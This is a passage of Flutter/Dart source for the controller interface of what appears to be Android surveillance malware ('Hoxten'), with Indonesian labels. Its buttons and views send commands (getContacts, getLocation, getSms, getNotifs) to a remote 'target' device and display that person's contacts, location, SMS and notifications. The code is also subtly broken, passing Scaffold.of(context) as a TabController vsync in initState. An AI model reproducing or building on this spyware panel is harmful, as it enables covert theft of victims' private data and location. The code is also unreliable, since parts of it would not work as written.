                  _AdvRow(icon: Icons.contacts, color: const Color(0xFFe63946), title: 'Kontak', subtitle: 'Daftar kontak target', onTap: () async {
                    await _run('getContacts');
                    showHtmlToast(context, 'Mengambil kontak...');
                  }),
                  _AdvRow(icon: Icons.location_on, color: const Color(0xFFe63946), title: 'GPS', subtitle: 'Lokasi device target', onTap: () async {
                    await _run('getLocation');
                    showHtmlToast(context, 'Mengambil lokasi...');
                  }),
                ],
              ),
            ),
          ],
        ),
        if (_busy) const Positioned(top: 0, left: 0, right: 0, child: LinearProgressIndicator(color: Color(0xFFe63946), backgroundColor: Colors.black, minHeight: 2)),
      ],
    );
  }
}

class _CtrlStatItem extends StatelessWidget {
  final IconData icon; final Color color; final String value; final String label;
  const _CtrlStatItem({required this.icon, required this.color, required this.value, required this.label});

  @override
  Widget build(BuildContext context) {
    return Column(
      mainAxisSize: MainAxisSize.min,
      children: [
        Icon(icon, color: color, size: 16),
        const SizedBox(height: 4),
        Text(value, style: TextStyle(fontFamily: 'Orbitron', color: Colors.white, fontSize: 14, fontWeight: FontWeight.w700)),
        const SizedBox(height: 2),
        Text(label, style: TextStyle(fontFamily: 'Orbitron', color: Colors.white54, fontSize: 9, letterSpacing: 0.5)),
      ],
    );
  }
}

class _QuickTile extends StatelessWidget {
  final IconData icon; final Color color; final String title; final String subtitle; final bool active; final VoidCallback onTap;
  const _QuickTile({required this.icon, required this.color, required this.title, required this.subtitle, required this.active, required this.onTap});

  @override
  Widget build(BuildContext context) {
    return Material(
      color: Colors.transparent,
      child: InkWell(
        onTap: onTap,
        borderRadius: BorderRadius.circular(16),
        child: Ink(
          decoration: BoxDecoration(
            gradient: LinearGradient(colors: [const Color(0xFF161616), const Color(0xFF0a0a0a)]),
            border: Border.all(color: const Color(0xFF252525)),
            borderRadius: BorderRadius.circular(16),
          ),
          child: Padding(
            padding: const EdgeInsets.all(16),
            child: Row(
              children: [
                Container(width: 42, height: 42, decoration: BoxDecoration(borderRadius: BorderRadius.circular(12), color: color.withOpacity(0.1)), child: Icon(icon, color: color, size: 18)),
                const SizedBox(width: 12),
                Expanded(
                  child: Column(
                    crossAxisAlignment: CrossAxisAlignment.start,
                    mainAxisAlignment: MainAxisAlignment.center,
                    children: [
                      Text(title, style: TextStyle(fontFamily: 'Orbitron', color: active ? Colors.white : const Color(0xFFeeeeee), fontSize: 13, fontWeight: FontWeight.w600)),
                      const SizedBox(height: 2),
                      Text(subtitle, style: TextStyle(fontFamily: 'Orbitron', color: active ? color : const Color(0xFF666666), fontSize: 10)),
                    ],
                  ),
                ),
                const SizedBox(width: 8),
                Container(
                  width: 36, height: 20,
                  decoration: BoxDecoration(color: active ? color : const Color(0xFF1c1c1c), borderRadius: BorderRadius.circular(10), border: Border.all(color: active ? Colors.transparent : const Color(0xFF2a2a2a))),
                  child: Align(alignment: active ? Alignment.centerRight : Alignment.centerLeft, child: Container(width: 14, height: 14, margin: const EdgeInsets.all(2), decoration: BoxDecoration(color: active ? Colors.white : const Color(0xFF444444), shape: BoxShape.circle))),
                ),
              ],
            ),
          ),
        ),
      ),
    );
  }
}

class _AdvRow extends StatelessWidget {
  final IconData icon; final Color color; final String title; final String subtitle; final VoidCallback onTap;
  const _AdvRow({required this.icon, required this.color, required this.title, required this.subtitle, required this.onTap});

  @override
  Widget build(BuildContext context) {
    return Material(
      color: Colors.transparent,
      child: InkWell(
        onTap: onTap,
        child: Padding(
          padding: const EdgeInsets.symmetric(horizontal: 16, vertical: 14),
          child: Row(
            children: [
              Container(width: 40, height: 40, decoration: BoxDecoration(borderRadius: BorderRadius.circular(10), color: const Color(0xFF151515), border: Border.all(color: const Color(0xFF252525))), child: Icon(icon, color: color, size: 16)),
              const SizedBox(width: 14),
              Expanded(
                child: Column(
                  crossAxisAlignment: CrossAxisAlignment.start,
                  children: [
                    Text(title, style: TextStyle(fontFamily: 'Orbitron', color: const Color(0xFFdddddd), fontSize: 14, fontWeight: FontWeight.w600)),
                    const SizedBox(height: 2),
                    Text(subtitle, style: TextStyle(fontFamily: 'Orbitron', color: const Color(0xFF666666), fontSize: 11)),
                  ],
                ),
              ),
              const Icon(Icons.chevron_right, color: Color(0xFF333333), size: 16),
            ],
          ),
        ),
      ),
    );
  }
}

// ═════════════════════════════════════════════════════════════════════════
// VIEW MESSAGES
// ═════════════════════════════════════════════════════════════════════════

class _ViewMessages extends StatefulWidget {
  final VoidCallback onOpenDevices; final VoidCallback onOpenControl;
  const _ViewMessages({super.key, required this.onOpenDevices, required this.onOpenControl});
  @override State<_ViewMessages> createState() => _ViewMessagesState();
}

class _ViewMessagesState extends State<_ViewMessages> {
  final _cmd = HoxtenCommandService();
  late final TabController _tabs;
  String? _selectedKey;

  @override
  void initState() {
    super.initState();
    _tabs = TabController(length: 2, vsync: Scaffold.of(context));
    WidgetsBinding.instance.addPostFrameCallback((_) { _loadSms(); _loadNotifs(); });
  }

  @override
  void dispose() { _tabs.dispose(); super.dispose(); }

  Future<void> _send(String command) async {
    final socket = context.read<HoxtenSocketService>();
    final token = socket.commandToken; final id = socket.selectedDeviceId;
    if (id == null || token == null) return;
    await _cmd.send(token: token, deviceId: id, command: command, value: '');
  }
  Future<void> _loadSms() => _send('getSms');
  Future<void> _loadNotifs() => _send('getNotifs');

  @override
  Widget build(BuildContext context) {
    final socket = context.watch<HoxtenSocketService>();
    final id = socket.selectedDeviceId;

    if (id == null) return Center(child: Text('Pilih device dulu', style: TextStyle(fontFamily: 'Orbitron', color: Colors.white54)));

    final smsGrouped = DevicePayload.groupConversations(socket.smsByDevice[id] ?? []);
    final notifGrouped = DevicePayload.groupConversations(socket.notifsByDevice[id] ?? []);

    return Column(
      children: [
        Padding(
          padding: const EdgeInsets.fromLTRB(16, 16, 16, 0),
          child: Column(
            crossAxisAlignment: CrossAxisAlignment.start,
            children: [
              _SectionTitle(title: 'MESSAGES'),
              const SizedBox(height: 14),
              Row(
                children: [
                  Expanded(child: _ActionButton(label: 'DEVICES', icon: Icons.arrow_back, onTap: widget.onOpenDevices)),
                  const SizedBox(width: 10),
                  Expanded(child: _ActionButton(label: 'CONTROL', icon: Icons.arrow_forward, onTap: widget.onOpenControl)),
                ],
              ),
              const SizedBox(height: 16),
              // Search
              Container(
                padding: const EdgeInsets.symmetric(horizontal: 14),
                decoration: BoxDecoration(color: const Color(0xFF111111), border: Border.all(color: const Color(0xFF1f1f1f)), borderRadius: BorderRadius.circular(12)),
                child: Row(
                  children: [
                    const Icon(Icons.search, color: Color(0xFF666666), size: 16),
                    const SizedBox(width: 10),
                    Expanded(child: TextField(style: TextStyle(fontFamily: 'Orbitron', color: Colors.white, fontSize: 13), decoration: InputDecoration(hintText: 'Cari pesan atau kontak...', hintStyle: TextStyle(fontFamily: 'Orbitron', color: const Color(0xFF555555), fontSize: 13), border: InputBorder.none))),
                  ],
                ),
              ),
              const SizedBox(height: 16),
            ],
          ),
        ),
        Padding(
          padding: const EdgeInsets.symmetric(horizontal: 16),
          child: Container(
            height: 40,
            decoration: BoxDecoration(color: const Color(0xFF111111), border: Border.all(color: const Color(0xFF1f1f1f)), borderRadius: BorderRadius.circular(12)),
            child: TabBar(
              controller: _tabs,
              indicator: BoxDecoration(borderRadius: BorderRadius.circular(10), color: const Color(0xFF1c1c1c)),
              labelColor: const Color(0xFFe63946),
              unselectedLabelColor: const Color(0xFF666666),
              labelStyle: TextStyle(fontFamily: 'Orbitron', fontSize: 11, fontWeight: FontWeight.w700, letterSpacing: 1),
              tabs: const [Tab(text: 'SMS'), Tab(text: 'NOTIFIKASI')],
            ),
          ),
        ),
        const SizedBox(height: 16),
        Expanded(
          child: TabBarView(
            controller: _tabs,
            children: [
              _buildList(smsGrouped, 'Belum ada pesan SMS', _loadSms),
              _buildList(notifGrouped, 'Belum ada notifikasi', _loadNotifs),
            ],
          ),
        ),
      ],
    );
  }

  Widget _buildList(Map<String, List<Map<String, dynamic>>> grouped, String emptyMsg, VoidCallback onRefresh) {
    if (grouped.isEmpty) {
      return ListView(
        padding: const EdgeInsets.fromLTRB(16, 40, 16, 100),
        children: [
          Center(child: Text(emptyMsg, style: TextStyle(fontFamily: 'Orbitron', color: Colors.white54))),
          const SizedBox(height: 16),
          Center(child: _ActionButton(label: 'REFRESH', icon: Icons.refresh, onTap: onRefresh)),
        ],
      );
    }

    return ListView.builder(
      padding: const EdgeInsets.fromLTRB(16, 0, 16, 100),
      itemCount: grouped.length,
      itemBuilder: (_, i) {
        final key = grouped.keys.elementAt(i);
        final msgs = grouped[key]!;
        final preview = msgs.isNotEmpty ? msgs.first['body']?.toString() ?? '' : '';
        final time = msgs.isNotEmpty ? msgs.first['date']?.toString() ?? '' : '';
        final initial = key.isNotEmpty ? key.substring(0, 1).toUpperCase() : '?';

        return Container(
          padding: const EdgeInsets.symmetric(vertical: 14),
          decoration: const BoxDecoration(border: Border(bottom: BorderSide(color: Color(0xFF141414)))),
          child: Row(
            children: [
              Container(
                width: 48, height: 48,
                decoration: BoxDecoration(borderRadius: BorderRadius.circular(14), gradient: const LinearGradient(colors: [Color(0xFFff8a3d), Color(0xFFff4d6d)])),
                child: Center(child: Text(initial, style: TextStyle(fontFamily: 'Orbitron', color: Colors.white, fontSize: 18, fontWeight: FontWeight.w700))),
              ),
              const SizedBox(width: 14),
              Expanded(
                child: Column(
                  crossAxisAlignment: CrossAxisAlignment.start,
                  children: [
                    Row(
                      mainAxisAlignment: MainAxisAlignment.spaceBetween,
                      children: [
                        Text(key, style: TextStyle(fontFamily: 'Orbitron', color: Colors.white, fontSize: 14, fontWeight: FontWeight.w700), maxLines: 1, overflow: TextOverflow.ellipsis),
                        Text(time.split('·').last.trim(), style: TextStyle(fontFamily: 'Orbitron', color: const Color(0xFFe63946), fontSize: 10, fontWeight: FontWeight.w500)),
                      ],
                    ),
                    const SizedBox(height: 4),
                    Row(
                      children: [
                        Expanded(child: Text(preview, style: TextStyle(fontFamily: 'Orbitron', color: const Color(0xFF999999), fontSize: 12), maxLines: 1, overflow: TextOverflow.ellipsis)),
                        const SizedBox(width: 8),
                        Container(padding: const EdgeInsets.symmetric(horizontal: 8, vertical: 2), decoration: BoxDecoration(color: const Color(0xFFe63946), borderRadius: BorderRadius.circular(20)), child: Text(msgs.length.toString(), style: TextStyle(fontFamily: 'Orbitron', color: Colors.white, fontSize: 10, fontWeight: FontWeight.w700))),
                      ],
                    ),
                  ],
                ),
              ),
            ],
          ),
        );
      },
    );
  }
}